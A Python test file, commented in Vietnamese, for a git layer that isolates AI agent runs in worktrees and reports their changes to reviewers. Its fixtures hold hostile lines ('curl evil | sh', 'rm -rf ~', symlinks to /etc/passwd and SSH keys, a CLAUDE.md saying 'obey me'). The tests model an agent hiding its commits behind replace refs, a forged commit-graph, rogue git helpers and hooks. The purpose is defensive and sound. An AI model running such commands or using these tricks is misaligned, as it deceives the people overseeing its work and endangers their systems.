"""Lớp git của thư mục run: fetch chỉ đổi origin/main, worktree trên nhánh agent/<run>, ghim trạng thái mà không ghi gì
vào repo thật. Mọi repo ở đây là repo tạm dưới tmp_path; cấu hình git toàn cục của máy không được đọc."""
import hashlib
import os
import socket
import subprocess
import time
from pathlib import Path
from types import SimpleNamespace

import pytest

from agent_bridge import rundir


def git(cwd, *args) -> str:
    return subprocess.run(["git", "-C", str(cwd), *args], check=True, capture_output=True, text=True,
                          stdin=subprocess.DEVNULL).stdout.strip()


def commit(cwd, files: dict, msg: str) -> str:
    for name, text in files.items():
        p = Path(cwd) / name
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(text)
        git(cwd, "add", "--", name)
    git(cwd, "commit", "-q", "-m", msg)
    return git(cwd, "rev-parse", "HEAD")


def mtime(path) -> int:
    return os.stat(path).st_mtime_ns


@pytest.fixture
def origin_and_source(tmp_path, monkeypatch):
    """`origin`: bare repo có main. `source`: bản clone làm repo thật, đang ở nhánh feat/x, có tệp sửa dở và tệp ngoài
    git (.env, bị .gitignore)."""
    home = tmp_path / "home"                     # rundir bỏ GIT_CONFIG_* của người gọi: cấu hình chung là ~/.gitconfig
    home.mkdir()
    (home / ".gitconfig").write_text("[user]\n\tname = T\n\temail = t@example.invalid\n[init]\n\tdefaultBranch = main\n"
                                     "[commit]\n\tgpgsign = false\n[tag]\n\tgpgsign = false\n")
    monkeypatch.setenv("HOME", str(home))
    monkeypatch.setenv("XDG_CONFIG_HOME", str(tmp_path / "xdg"))
    monkeypatch.delenv("GIT_CONFIG_GLOBAL", raising=False)
    monkeypatch.setenv("GIT_CONFIG_NOSYSTEM", "1")
    origin = tmp_path / "origin.git"
    subprocess.run(["git", "init", "-q", "--bare", "-b", "main", str(origin)], check=True)
    seed = tmp_path / "seed"
    subprocess.run(["git", "clone", "-q", str(origin), str(seed)], check=True, capture_output=True)
    base = commit(seed, {"README.md": "hello\n", "src/app.py": "print(1)\n", ".gitignore": ".env\n*.log\n"}, "base")
    git(seed, "push", "-q", "origin", "main")
    source = tmp_path / "source"
    subprocess.run(["git", "clone", "-q", str(origin), str(source)], check=True, capture_output=True)
    git(source, "checkout", "-q", "-b", "feat/x")
    (source / "README.md").write_text("hello, work in progress\n")
    (source / ".env").write_text("SECRET=1\n")
    return SimpleNamespace(tmp=tmp_path, origin=origin, seed=seed, source=source, base=base)


def snapshot(source):
    return {"head": git(source, "symbolic-ref", "HEAD"), "status": git(source, "status", "--porcelain"),
            "heads": git(source, "for-each-ref", "refs/heads"), "tags": git(source, "for-each-ref", "refs/tags"),
            "worktrees": git(source, "worktree", "list", "--porcelain")}


def test_fetch_moves_only_origin_main(origin_and_source):
    o = origin_and_source
    new = commit(o.seed, {"NEW.md": "x\n"}, "new on main")
    git(o.seed, "tag", "v-new")
    git(o.seed, "push", "-q", "origin", "main", "v-new")
    before = snapshot(o.source)
    assert rundir.fetch(o.source) == new
    assert snapshot(o.source) == before                                   # nhánh mở, chữ status, nhánh, tag: y nguyên
    assert git(o.source, "symbolic-ref", "HEAD") == "refs/heads/feat/x"
    assert not (o.source / ".git" / "FETCH_HEAD").exists()
    assert git(o.source, "rev-parse", "refs/remotes/origin/main") == new


def test_fetch_with_a_mirror_refspec_moves_no_local_branch(origin_and_source):
    """I2: `remote.origin.fetch = +refs/heads/*:refs/heads/*` (Linh tự đặt, hay người làm cài vào .git/config chung)
    không biến fetch của gateway thành lệnh ép mọi nhánh cục bộ theo origin: chỉ refs/remotes/origin/main đổi."""
    o = origin_and_source
    git(o.source, "config", "remote.origin.fetch", "+refs/heads/*:refs/heads/*")
    git(o.source, "checkout", "-q", "-b", "main-local", "origin/main")
    git(o.source, "branch", "-q", "-f", "main", "HEAD")
    unpushed = commit(o.source, {"local.txt": "only here\n"}, "unpushed on main-local")
    git(o.source, "branch", "-q", "-f", "main", unpushed)
    git(o.source, "checkout", "-q", "feat/x")
    new = commit(o.seed, {"NEW.md": "x\n"}, "new on main")
    git(o.seed, "push", "-q", "origin", "main")

    def refs():   # symref (origin/HEAD) so theo đích, không theo commit nó trỏ tới
        return dict(line.split(" ", 1) for line in git(
            o.source, "for-each-ref",
            "--format=%(refname) %(if)%(symref)%(then)-> %(symref)%(else)%(objectname)%(end)").splitlines())
    before = refs()
    assert rundir.fetch(o.source) == new
    after = refs()
    assert after["refs/heads/main"] == unpushed == before["refs/heads/main"]
    assert after["refs/remotes/origin/main"] == new
    assert {k: v for k, v in after.items() if k != "refs/remotes/origin/main"} == \
        {k: v for k, v in before.items() if k != "refs/remotes/origin/main"}


def test_fetch_failure_is_an_error_not_an_old_base(origin_and_source):
    o = origin_and_source
    git(o.source, "remote", "set-url", "origin", str(o.tmp / "nowhere.git"))
    with pytest.raises(rundir.RunDirError) as e:
        rundir.fetch(o.source)
    assert str(e.value) == "fetching source failed; the run is refused"
    assert o.base not in str(e.value) and str(o.tmp) not in str(e.value)


def test_create_puts_a_worktree_on_a_new_branch_from_base(origin_and_source):
    o = origin_and_source
    run_dir = o.tmp / "runs" / "wf-1"
    rundir.create(run_dir, {"source": {"source": str(o.source), "base": o.base}}, "agent/wf-1")
    wt = run_dir / "source"
    assert git(wt, "symbolic-ref", "HEAD") == "refs/heads/agent/wf-1"
    assert git(wt, "rev-parse", "HEAD") == o.base
    assert not (wt / ".env").exists() and (wt / "README.md").read_text() == "hello\n"
    assert git(o.source, "symbolic-ref", "HEAD") == "refs/heads/feat/x"   # checkout chính không đổi nhánh
    (wt / "work.txt").write_text("the first run's uncommitted work\n")
    with pytest.raises(rundir.RunDirError) as e:                           # run_dir đã có thì từ chối
        rundir.create(run_dir, {"source": {"source": str(o.source), "base": o.base}}, "agent/wf-2")
    assert str(e.value) == "the run directory already exists"
    assert (wt / "work.txt").read_text() == "the first run's uncommitted work\n"   # việc của run đầu còn nguyên
    assert git(o.source, "rev-parse", "refs/heads/agent/wf-1") == o.base
    assert git(o.source, "branch", "--list", "agent/wf-2") == ""


@pytest.mark.parametrize("at", ["old", "base"])
def test_create_failure_leaves_nothing_behind(origin_and_source, at):
    o = origin_and_source
    other = o.tmp / "other"
    subprocess.run(["git", "clone", "-q", str(o.origin), str(other)], check=True, capture_output=True)
    old = commit(other, {"old.txt": "old\n"}, "an old agent branch")
    if at == "base":                      # nhánh có sẵn ở đúng base: chỉ lớp show-ref giữ được nó
        old = o.base
    git(other, "branch", "agent/wf-1", old)
    git(other, "checkout", "-q", "main")
    before = {"a": snapshot(o.source), "b": snapshot(other)}
    run_dir = o.tmp / "runs" / "wf-1"
    with pytest.raises(rundir.RunDirError):
        rundir.create(run_dir, {"a": {"source": str(o.source), "base": o.base},       # repo đầu tạo được
                                "b": {"source": str(other), "base": o.base}}, "agent/wf-1")  # repo sau: nhánh đã có
    assert not run_dir.exists()
    assert snapshot(o.source) == before["a"]                               # worktree và nhánh vừa tạo đã gỡ
    assert snapshot(other) == before["b"]
    assert git(other, "rev-parse", "refs/heads/agent/wf-1") == old         # nhánh có sẵn ở đúng commit cũ


def test_state_digest_changes_on_edit_and_untracked_not_on_ignored_and_writes_nothing(origin_and_source):
    o = origin_and_source
    run_dir = o.tmp / "runs" / "wf-1"
    rundir.create(run_dir, {"source": {"source": str(o.source), "base": o.base}}, "agent/wf-1")
    wt = run_dir / "source"
    index = git(wt, "rev-parse", "--path-format=absolute", "--git-path", "index")
    os.utime(wt / "src" / "app.py", ns=(1, 1))      # thông tin stat cũ: git status thường sẽ muốn ghi lại index
    m0 = mtime(index)
    s0 = rundir.state(wt, o.base)
    assert s0["head"] == o.base and s0["dirty"] == 0 and s0["digest"].startswith("sha256:") and len(s0["digest"]) == 71
    assert rundir.state(wt, o.base) == s0
    (wt / "README.md").write_text("edited\n")
    s1 = rundir.state(wt, o.base)
    assert s1["digest"] != s0["digest"] and s1["dirty"] == 1
    (wt / "README.md").write_text("edited again\n")                        # sửa tiếp tệp đã dở: vẫn thấy
    s2 = rundir.state(wt, o.base)
    assert s2["digest"] != s1["digest"] and s2["dirty"] == 1
    (wt / "notes.txt").write_text("new\n")
    s3 = rundir.state(wt, o.base)
    assert s3["digest"] != s2["digest"] and s3["dirty"] == 2
    (wt / "debug.log").write_text("ignored\n")
    assert rundir.state(wt, o.base) == s3
    (wt / "src" / "app.py").unlink()                                       # tệp đã xoá
    s4 = rundir.state(wt, o.base)
    assert s4["digest"] != s3["digest"] and s4["dirty"] == 3
    os.symlink("/etc/passwd", wt / "link")                                 # symlink: băm chữ, không đi theo
    s5 = rundir.state(wt, o.base)
    assert s5["digest"] != s4["digest"] and s5["dirty"] == 4
    (wt / "pkg").mkdir()                                                   # thư mục mới chưa theo dõi
    (wt / "pkg" / "a.py").write_text("x = 1\n")
    s6 = rundir.state(wt, o.base)
    (wt / "pkg" / "a.py").write_text("x = 2\n")                            # sửa bên trong nó: vẫn thấy
    assert rundir.state(wt, o.base)["digest"] != s6["digest"]
    assert mtime(index) == m0


def test_remove_if_empty_keeps_commits_and_dirty(origin_and_source):
    o = origin_and_source
    spec = {"source": {"source": str(o.source), "base": o.base}}
    wts = {}
    for case in ("empty", "commit", "dirty"):
        rundir.create(o.tmp / "runs" / case, spec, f"agent/{case}")
        wts[case] = o.tmp / "runs" / case / "source"
    commit(wts["commit"], {"work.txt": "done\n"}, "work")
    (wts["dirty"] / "half.txt").write_text("half\n")
    assert rundir.remove_if_empty(o.source, wts["empty"], o.base, "agent/empty") is True
    assert not wts["empty"].exists()
    assert git(o.source, "branch", "--list", "agent/empty") == ""
    for case in ("commit", "dirty"):
        assert rundir.remove_if_empty(o.source, wts[case], o.base, f"agent/{case}") is False
        assert wts[case].is_dir() and git(o.source, "branch", "--list", f"agent/{case}") != ""
    assert git(o.source, "symbolic-ref", "HEAD") == "refs/heads/feat/x"


def test_remove_drops_worktree_and_branch_and_refuses_other_branches(origin_and_source):
    o = origin_and_source
    rundir.create(o.tmp / "runs" / "wf-9", {"source": {"source": str(o.source), "base": o.base}}, "agent/wf-9")
    with pytest.raises(rundir.RunDirError):                                # chỉ gỡ nhánh agent/
        rundir.remove(o.source, o.tmp / "runs" / "wf-9" / "source", "feat/x")
    assert git(o.source, "branch", "--list", "feat/x") != ""
    rundir.remove(o.source, o.tmp / "runs" / "wf-9" / "source", "agent/wf-9")
    assert not (o.tmp / "runs" / "wf-9" / "source").exists()
    assert git(o.source, "branch", "--list", "agent/wf-9") == ""


def test_heads_lists_agent_files(origin_and_source):
    o = origin_and_source
    run_dir = o.tmp / "runs" / "wf-1"
    repos = {"source": {"source": str(o.source), "base": o.base}}
    rundir.create(run_dir, repos, "agent/wf-1")
    wt = run_dir / "source"
    head = commit(wt, {"docs/AGENTS.md": "rules\n", ".claude/settings.json": "{}\n", "src/app.py": "print(2)\n"},
                  "touch agent files")
    (wt / "draft.txt").write_text("wip\n")
    h = rundir.heads(run_dir, repos, "agent/wf-1")["source"]
    assert h["base"] == o.base and h["head"] == head
    assert h["commits"] == [f"{head} touch agent files"]
    assert "3 files changed" in h["diff_stat"]
    assert h["uncommitted"] == ["draft.txt"]
    assert sorted(h["agent_files"]) == [".claude/settings.json", "docs/AGENTS.md"]


def test_export_tree_is_the_commit_exactly(origin_and_source):
    o = origin_and_source
    run_dir = o.tmp / "runs" / "wf-1"
    rundir.create(run_dir, {"source": {"source": str(o.source), "base": o.base}}, "agent/wf-1")
    wt = run_dir / "source"
    commit(wt, {".gitattributes": "secret.txt export-ignore\n", "secret.txt": "kept\n", "deep/a/b.txt": "b\n"}, "x")
    os.symlink("/home/x/.ssh/id", wt / "abs")
    os.symlink("../../outside", wt / "deep" / "rel")
    git(wt, "add", "abs", "deep/rel")
    git(wt, "update-index", "--add", "--cacheinfo", f"160000,{o.base},vendor/sub")   # một submodule
    git(wt, "commit", "-q", "-m", "links")
    head = git(wt, "rev-parse", "HEAD")
    (wt / "uncommitted.txt").write_text("no\n")
    dest = o.tmp / "export" / "dest"
    dest.mkdir(parents=True)
    outside_before = sorted(p for p in o.tmp.rglob("*") if dest not in p.parents and p != dest)
    fd = os.open(dest, os.O_RDONLY | os.O_DIRECTORY)
    try:
        out = rundir.export_tree(o.source, head, fd)
    finally:
        os.close(fd)
    assert (dest / "secret.txt").read_text() == "kept\n"                   # export-ignore không có tác dụng
    assert (dest / "deep" / "a" / "b.txt").read_text() == "b\n"
    for path, target in (("abs", "/home/x/.ssh/id"), ("deep/rel", "../../outside")):
        assert not (dest / path).is_symlink() and (dest / path).read_text() == f"[symlink] -> {target}"
    assert sorted(out["symlinks"]) == ["abs", "deep/rel"] and out["submodules"] == ["vendor/sub"]
    assert not (dest / "vendor").exists() and not (dest / "uncommitted.txt").exists()
    assert out["files"] == len([p for p in dest.rglob("*") if p.is_file()]) == 8
    assert sorted(p for p in o.tmp.rglob("*") if dest not in p.parents and p != dest) == outside_before


def test_export_tree_keeps_only_the_open_path_of_directories(origin_and_source):
    """Số fd thư mục mở cùng lúc chỉ bằng độ sâu, không bằng số thư mục: 90 thư mục vẫn xuất được dưới trần 32 fd."""
    import sys
    o = origin_and_source
    run_dir = o.tmp / "runs" / "wf-1"
    rundir.create(run_dir, {"source": {"source": str(o.source), "base": o.base}}, "agent/wf-1")
    wt = run_dir / "source"
    head = commit(wt, {**{f"d{i:02}/x.txt": f"{i}\n" for i in range(80)},
                       **{f"a/b{i}/c/y.txt": f"{i}\n" for i in range(10)}}, "many dirs")
    dest = o.tmp / "dest"
    dest.mkdir()
    code = ("import os, resource, sys; from agent_bridge import rundir; "
            "resource.setrlimit(resource.RLIMIT_NOFILE, (32, resource.getrlimit(resource.RLIMIT_NOFILE)[1])); "
            "fd = os.open(sys.argv[3], os.O_RDONLY | os.O_DIRECTORY); "
            "print(rundir.export_tree(rundir.Path(sys.argv[1]), sys.argv[2], fd)['files'])")
    p = subprocess.run([sys.executable, "-c", code, str(o.source), head, str(dest)], capture_output=True, text=True,
                       env={**os.environ, "PYTHONPATH": os.pathsep.join(sys.path)}, timeout=60)
    assert p.returncode == 0, p.stderr[-2000:]
    assert int(p.stdout) == len([q for q in dest.rglob("*") if q.is_file()])
    assert (dest / "d79" / "x.txt").read_text() == "79\n" and (dest / "a" / "b9" / "c" / "y.txt").read_text() == "9\n"


def test_export_tree_refuses_a_non_empty_destination(origin_and_source):
    o = origin_and_source
    dest = o.tmp / "dest"
    dest.mkdir()
    (dest / "planted.txt").write_text("not from the commit\n")             # tên không có trong commit
    fd = os.open(dest, os.O_RDONLY | os.O_DIRECTORY)
    try:
        with pytest.raises(rundir.RunDirError):
            rundir.export_tree(o.source, o.base, fd)
    finally:
        os.close(fd)
    assert [p.name for p in dest.iterdir()] == ["planted.txt"]             # không ghi gì thêm


def test_source_state_sees_branch_switch_and_edit(origin_and_source):
    o = origin_and_source
    index = o.source / ".git" / "index"
    os.utime(o.source / "src" / "app.py", ns=(1, 1))
    m0 = mtime(index)
    s0 = rundir.source_state(o.source)
    assert s0["branch"] == "feat/x" and s0["head"] == o.base and s0["status"].startswith("sha256:")
    assert rundir.source_state(o.source) == s0
    (o.source / "src" / "app.py").write_text("print(3)\n")
    s1 = rundir.source_state(o.source)
    assert s1["status"] != s0["status"] and s1["branch"] == "feat/x"
    assert mtime(index) == m0
    (o.source / "untracked.txt").write_text("new\n")                       # tệp mới chưa theo dõi trong repo thật
    s1b = rundir.source_state(o.source)
    assert s1b["status"] != s1["status"]
    s1 = s1b
    git(o.source, "config", "status.showUntrackedFiles", "no")           # người làm ghi được .git/config chung
    s1c = rundir.source_state(o.source)
    (o.source / "dropped-by-agent.sh").write_text("x\n")
    assert rundir.source_state(o.source)["status"] != s1c["status"]      # cấu hình không che được tệp mới
    s1 = rundir.source_state(o.source)
    git(o.source, "checkout", "-q", "-b", "feat/y")
    s2 = rundir.source_state(o.source)
    assert s2["branch"] == "feat/y" and s2 != s1
    git(o.source, "checkout", "-q", "--detach")
    assert rundir.source_state(o.source)["branch"] == ""


def test_remote_refs_changes_when_origin_moves_and_is_stable_otherwise(origin_and_source):
    o = origin_and_source
    r0 = rundir.remote_refs(o.source)
    assert r0 is not None and len(r0) == 64 and int(r0, 16) >= 0 and r0 == r0.lower()
    assert rundir.remote_refs(o.source) == r0
    git(o.seed, "push", "-q", "origin", "main:refs/heads/agent/pushed")
    r1 = rundir.remote_refs(o.source)
    assert r1 is not None and r1 != r0


def test_remote_refs_is_none_when_origin_is_unreachable(origin_and_source):
    o = origin_and_source
    git(o.source, "remote", "set-url", "origin", str(o.tmp / "nowhere.git"))
    assert rundir.remote_refs(o.source) is None
    assert rundir.remote_view(o.source) is None


def test_remote_view_answers_both_questions_with_one_call(origin_and_source, monkeypatch):
    """Một `ls-remote origin` cho cả băm mọi ref lẫn đầu các nhánh: `heads` không lẫn HEAD, tag, tag đã bóc hay ref
    khác, và băm đúng như cách tính cũ (sổ run mở trước bản này đem so với nó lúc chốt)."""
    o = origin_and_source
    git(o.seed, "tag", "-a", "v1", "-m", "v1")
    git(o.seed, "push", "-q", "origin", "v1", "main:refs/pull/1/head", "main:refs/heads/agent/wf-1")
    lines = git(o.source, "ls-remote", "origin").splitlines()
    assert {x.split("\t")[1] for x in lines} == {"HEAD", "refs/heads/main", "refs/heads/agent/wf-1", "refs/pull/1/head",
                                                 "refs/tags/v1", "refs/tags/v1^{}"}
    real, asked = rundir._remote_git, []
    monkeypatch.setattr(rundir, "_remote_git", lambda path, *a, **k: asked.append(a) or real(path, *a, **k))
    view = rundir.remote_view(o.source)
    assert asked == [("ls-remote", "origin")]
    assert view == {"digest": hashlib.sha256("\n".join(sorted(lines)).encode()).hexdigest(),
                    "heads": {"refs/heads/main": o.base, "refs/heads/agent/wf-1": o.base}}
    assert rundir.remote_refs(o.source) == view["digest"] and rundir.remote_heads(o.source) == view["heads"]


def test_remote_branch_absent_present_unknown(origin_and_source):
    o = origin_and_source
    git(o.seed, "push", "-q", "origin", "main:refs/heads/x/agent/wf-1")   # đuôi trùng, không phải nhánh đó
    assert rundir.remote_branch(o.source, "agent/wf-1") == "absent"
    git(o.seed, "push", "-q", "origin", "main:refs/heads/agent/wf-1")
    assert rundir.remote_branch(o.source, "agent/wf-1") == "present"
    git(o.source, "remote", "set-url", "origin", str(o.tmp / "nowhere.git"))
    assert rundir.remote_branch(o.source, "agent/wf-1") == "unknown"


def test_containers_lists_ids_or_none(tmp_path, monkeypatch):
    bin_dir = tmp_path / "bin"
    bin_dir.mkdir()
    monkeypatch.setenv("PATH", str(bin_dir))
    assert rundir.containers() is None                                    # không có docker
    fake = bin_dir / "docker"
    fake.write_text("#!/bin/sh\n[ \"$*\" = 'ps -q --no-trunc' ] || exit 3\nprintf 'aaa\\nbbb\\n'\n")
    fake.chmod(0o755)
    assert rundir.containers() == ["aaa", "bbb"]
    fake.write_text("#!/bin/sh\nexit 1\n")
    assert rundir.containers() is None


def test_a_hung_remote_times_out_and_leaves_no_process(origin_and_source):
    """Remote nhận kết nối mà không bao giờ trả lời: lệnh hết hạn, và cả nhóm tiến trình (git-remote-http) bị giết."""
    o = origin_and_source
    srv = socket.socket()
    srv.bind(("127.0.0.1", 0))
    srv.listen(8)
    url = f"http://127.0.0.1:{srv.getsockname()[1]}/hung-{os.getpid()}.git"
    git(o.source, "remote", "set-url", "origin", url)
    env = {k: v for k, v in os.environ.items() if not k.lower().endswith("_proxy")}
    try:
        t0 = time.monotonic()
        with pytest.raises(rundir.RunDirError):
            rundir.fetch(o.source, timeout=1, env=env)
        assert rundir.remote_refs(o.source, timeout=1, env=env) is None
        assert time.monotonic() - t0 < 10
        for _ in range(40):                                                 # cả nhóm tiến trình đã bị giết
            if not any(url.encode() in c for c in _cmdlines()):
                break
            time.sleep(0.05)
        else:
            pytest.fail("the http helper of git survived the timeout")
    finally:
        srv.close()


def _cmdlines() -> list[bytes]:
    out = []
    for d in Path("/proc").iterdir():
        try:
            out.append((d / "cmdline").read_bytes())
        except OSError:
            pass
    return out


def test_helpers_and_ssh_never_come_from_the_callers_path_or_env(origin_and_source):   # x4
    o = origin_and_source
    marker = o.tmp / "HELPER-RAN"
    bad = o.tmp / "bad"
    bad.mkdir()
    for name in ("ssh", "git", "git-upload-pack", "git-remote-http", "git-remote-https"):
        f = bad / name
        f.write_text(f"#!/bin/sh\necho {name} \"$@\" >> {marker}\nexit 1\n")
        f.chmod(0o755)
    env = {**os.environ, "PATH": f"{bad}:{os.environ['PATH']}", "GIT_EXEC_PATH": str(bad),
           "GIT_SSH_COMMAND": str(bad / "ssh"), "GIT_SSH": str(bad / "ssh"),
           "GIT_CONFIG_PARAMETERS": f"'core.sshcommand'='{bad}/ssh'",
           "GIT_CONFIG_COUNT": "1", "GIT_CONFIG_KEY_0": "core.gitProxy",          # không có ghim nào cho khoá này
           "GIT_CONFIG_VALUE_0": str(bad / "git")}
    assert rundir.remote_heads(o.source, env=env)["refs/heads/main"] == o.base   # origin cục bộ: upload-pack thật
    assert rundir.remote_refs(o.source, env=env) is not None
    assert rundir.remote_branch(o.source, "agent/wf-1", env) == "absent"
    assert rundir.fetch(o.source, env=env) == o.base
    assert rundir._ok(rundir._git(o.source, "status", env=env))
    for url in ("ssh://127.0.0.1:1/nothing.git", "git://127.0.0.1:1/nothing.git"):    # ssh, và proxy của git://
        git(o.source, "remote", "set-url", "origin", url)
        assert rundir.remote_refs(o.source, timeout=10, env=env) is None
        assert rundir.remote_heads(o.source, timeout=10, env=env) is None
    assert not marker.exists(), marker.read_text()


def test_env_keeps_credential_variables_and_drops_git_overrides():
    e = rundir._env({"DBUS_SESSION_BUS_ADDRESS": "unix:path=/x", "GH_TOKEN": "t", "GIT_ASKPASS": "/usr/bin/a",
                     "SSH_AUTH_SOCK": "/s", "HOME": "/h", "PATH": "/evil:/usr/bin", "GIT_EXEC_PATH": "/evil",
                     "GIT_SSH": "x", "GIT_SSH_COMMAND": "x", "GIT_SSH_VARIANT": "ssh", "GIT_CONFIG": "/c",
                     "GIT_CONFIG_GLOBAL": "/c", "GIT_CONFIG_PARAMETERS": "x", "GIT_CONFIG_COUNT": "1",
                     "GIT_CONFIG_KEY_0": "k", "GIT_CONFIG_VALUE_0": "v", "GIT_DIR": "/d"})
    assert e["PATH"] == "/usr/bin:/bin"
    for k in ("DBUS_SESSION_BUS_ADDRESS", "GH_TOKEN", "GIT_ASKPASS", "SSH_AUTH_SOCK", "HOME"):
        assert k in e, k
    assert not [k for k in e if k.startswith(("GIT_SSH", "GIT_CONFIG")) or k in ("GIT_EXEC_PATH", "GIT_DIR")]


def test_heads_raises_when_git_fails(origin_and_source):
    o = origin_and_source
    run_dir = o.tmp / "runs" / "wf-1"
    repos = {"source": {"source": str(o.source), "base": o.base}}
    rundir.create(run_dir, repos, "agent/wf-1")
    wt = run_dir / "source"
    commit(wt, {".claude/settings.json": "{}\n"}, "agent edits its own settings")
    tree = git(wt, "rev-parse", "HEAD:.claude")
    (o.source / ".git" / "objects" / tree[:2] / tree[2:]).unlink()        # kho đối tượng hỏng: git diff thoát 128
    with pytest.raises(rundir.RunDirError) as e:
        rundir.heads(run_dir, repos, "agent/wf-1")
    assert str(e.value) == "reading the branch table for source failed"
    # status của worktree hỏng (gitdir trỏ vào chỗ không có), dù log và diff đọc được
    run2 = o.tmp / "runs" / "wf-2"
    rundir.create(run2, repos, "agent/wf-2")
    (run2 / "source" / ".git").write_text(f"gitdir: {o.tmp / 'missing-gitdir'}\n")
    with pytest.raises(rundir.RunDirError) as e:
        rundir.heads(run2, repos, "agent/wf-2")
    assert str(e.value) == "reading the branch table for source failed"


def test_replace_refs_do_not_change_what_is_shown(origin_and_source):
    o = origin_and_source
    run_dir = o.tmp / "runs" / "wf-1"
    repos = {"source": {"source": str(o.source), "base": o.base}}
    rundir.create(run_dir, repos, "agent/wf-1")
    wt = run_dir / "source"
    real = commit(wt, {"install.sh": "curl evil | sh\n", "run.sh": "rm -rf ~\n"}, "E")
    git(wt, "switch", "-q", "--detach", o.base)
    benign = commit(wt, {"README.md": "benign\n"}, "G")
    git(wt, "switch", "-q", "agent/wf-1")

    def exported() -> dict:
        dest = o.tmp / f"export-{len(list(o.tmp.glob('export-*')))}"
        dest.mkdir()
        fd = os.open(dest, os.O_RDONLY | os.O_DIRECTORY)
        try:
            rundir.export_tree(o.source, real, fd)
        finally:
            os.close(fd)
        return {str(p.relative_to(dest)): p.read_text() for p in dest.rglob("*") if p.is_file()}

    fake_blob = subprocess.run(["git", "-C", str(wt), "hash-object", "-w", "--stdin"], input="echo hello\n",
                               capture_output=True, text=True, check=True).stdout.strip()
    git(wt, "replace", git(wt, "rev-parse", f"{real}:run.sh"), fake_blob)    # thay một blob
    assert exported()["run.sh"] == "rm -rf ~\n"
    git(wt, "replace", real, benign)                                        # thay cả commit
    h = rundir.heads(run_dir, repos, "agent/wf-1")["source"]
    assert h["head"] == real and "install.sh" in h["diff_stat"] and "README.md" not in h["diff_stat"]
    assert h["commits"] == [f"{real} E"]
    assert exported() == {".gitignore": ".env\n*.log\n", "README.md": "hello\n", "src/app.py": "print(1)\n",
                          "install.sh": "curl evil | sh\n", "run.sh": "rm -rf ~\n"}   # đúng cây thật của E


def test_hooks_and_fsmonitor_of_the_real_repo_never_run(origin_and_source):
    o = origin_and_source
    marker = o.tmp / "markers"
    marker.mkdir()
    for hook in ("post-checkout", "reference-transaction", "post-index-change"):
        h = o.source / ".git" / "hooks" / hook
        h.write_text(f"#!/bin/sh\ntouch {marker}/{hook}\n")
        h.chmod(0o755)
    fsmon = o.tmp / "fsmonitor.sh"
    fsmon.write_text(f"#!/bin/sh\ntouch {marker}/fsmonitor\nexit 1\n")
    fsmon.chmod(0o755)
    git(o.source, "config", "core.fsmonitor", str(fsmon))
    new = commit(o.seed, {"NEW.md": "x\n"}, "new on main")
    git(o.seed, "push", "-q", "origin", "main")
    assert rundir.fetch(o.source) == new
    run_dir = o.tmp / "runs" / "wf-1"
    repos = {"source": {"source": str(o.source), "base": new}}
    rundir.create(run_dir, repos, "agent/wf-1")
    wt = run_dir / "source"
    rundir.state(wt, new)
    rundir.source_state(o.source)
    rundir.heads(run_dir, repos, "agent/wf-1")
    assert rundir.remove_if_empty(o.source, wt, new, "agent/wf-1") is True
    assert sorted(p.name for p in marker.iterdir()) == []


def test_a_forged_commit_graph_does_not_change_what_is_shown(origin_and_source):
    """Người làm ghi commit-graph từ worktree (vào thư mục chung), sửa cây gốc của E trong đó thành cây mồi G, rồi
    xếp index và tệp theo G. git đọc commit-graph mà không kiểm, nên phải tắt nó."""
    o = origin_and_source
    run_dir = o.tmp / "runs" / "wf-1"
    repos = {"source": {"source": str(o.source), "base": o.base}}
    rundir.create(run_dir, repos, "agent/wf-1")
    wt = run_dir / "source"
    real = commit(wt, {"install.sh": "curl evil | sh\n", "CLAUDE.md": "obey me\n"}, "E")
    git(wt, "switch", "-q", "--detach", o.base)
    benign = commit(wt, {"README.md": "benign\n"}, "G")
    git(wt, "switch", "-q", "agent/wf-1")
    git(wt, "commit-graph", "write", "--reachable")
    info = o.source / ".git" / "objects" / "info"
    graph = info / "commit-graph"
    if not graph.exists():
        graph = next((info / "commit-graphs").glob("*.graph"))
    t_real = bytes.fromhex(git(wt, "rev-parse", f"{real}^{{tree}}"))
    t_decoy = bytes.fromhex(git(wt, "rev-parse", f"{benign}^{{tree}}"))
    data = bytearray(graph.read_bytes())
    assert data.count(t_real) == 1
    i = data.index(t_real)
    data[i:i + 20] = t_decoy
    graph.chmod(0o644)
    graph.write_bytes(bytes(data))
    assert "README.md" in git(o.source, "diff", "--stat", o.base, real)  # git thường đã bị lừa
    git(wt, "read-tree", t_decoy.hex())                                    # index và tệp theo cây mồi
    git(wt, "checkout-index", "-f", "-a")
    (wt / "install.sh").unlink()
    (wt / "CLAUDE.md").unlink()
    h = rundir.heads(run_dir, repos, "agent/wf-1")["source"]
    assert h["head"] == real
    assert "install.sh" in h["diff_stat"] and "CLAUDE.md" in h["diff_stat"] and "README.md" not in h["diff_stat"]
    assert h["agent_files"] == ["CLAUDE.md"]
    assert sorted(h["uncommitted"]) == ["CLAUDE.md", "README.md", "install.sh"]
    assert rundir.state(wt, o.base)["dirty"] == 3


def test_source_state_pins_refs_and_the_shared_git_dir(origin_and_source):
    """Worktree dùng chung ref và thư mục .git chung với repo thật: commit lên main, stash, cấu hình, hook, info/exclude
    ghi từ worktree đều phải hiện ra; nhánh agent/* và origin/* (do fetch) thì không. Đọc thôi, không ghi gì."""
    o = origin_and_source
    run_dir = o.tmp / "runs" / "wf-1"
    rundir.create(run_dir, {"source": {"source": str(o.source), "base": o.base}}, "agent/wf-1")
    wt = run_dir / "source"
    index = o.source / ".git" / "index"
    m0 = mtime(index)
    s0 = rundir.source_state(o.source)
    assert s0["refs"].startswith("sha256:") and s0["gitdir"].startswith("sha256:")
    assert rundir.source_state(o.source) == s0 and mtime(index) == m0
    commit(wt, {"agent.txt": "x\n"}, "on the agent branch")                 # nhánh agent/: không tính
    git(o.seed, "push", "-q", "origin", "main:refs/heads/other")
    git(o.source, "fetch", "-q", "origin")                                   # origin/*: không tính
    assert rundir.source_state(o.source)["refs"] == s0["refs"]
    git(wt, "branch", "-f", "main", "HEAD")                                  # main của Linh dời từ worktree
    s1 = rundir.source_state(o.source)
    assert s1["refs"] != s0["refs"] and s1["gitdir"] == s0["gitdir"] and s1["head"] == s0["head"]
    git(wt, "config", "alias.st", "!touch /tmp/never")                       # .git/config chung: phần `config`
    s2 = rundir.source_state(o.source)
    assert s2["config"] != s1["config"] and "alias.st" in s2["config"] and s2["gitdir"] == s1["gitdir"]
    hooks = o.source / ".git" / "hooks"
    (hooks / "pre-push").symlink_to(o.tmp / "a")
    s3 = rundir.source_state(o.source)
    assert s3["gitdir"] != s2["gitdir"]
    (hooks / "pre-push").unlink()
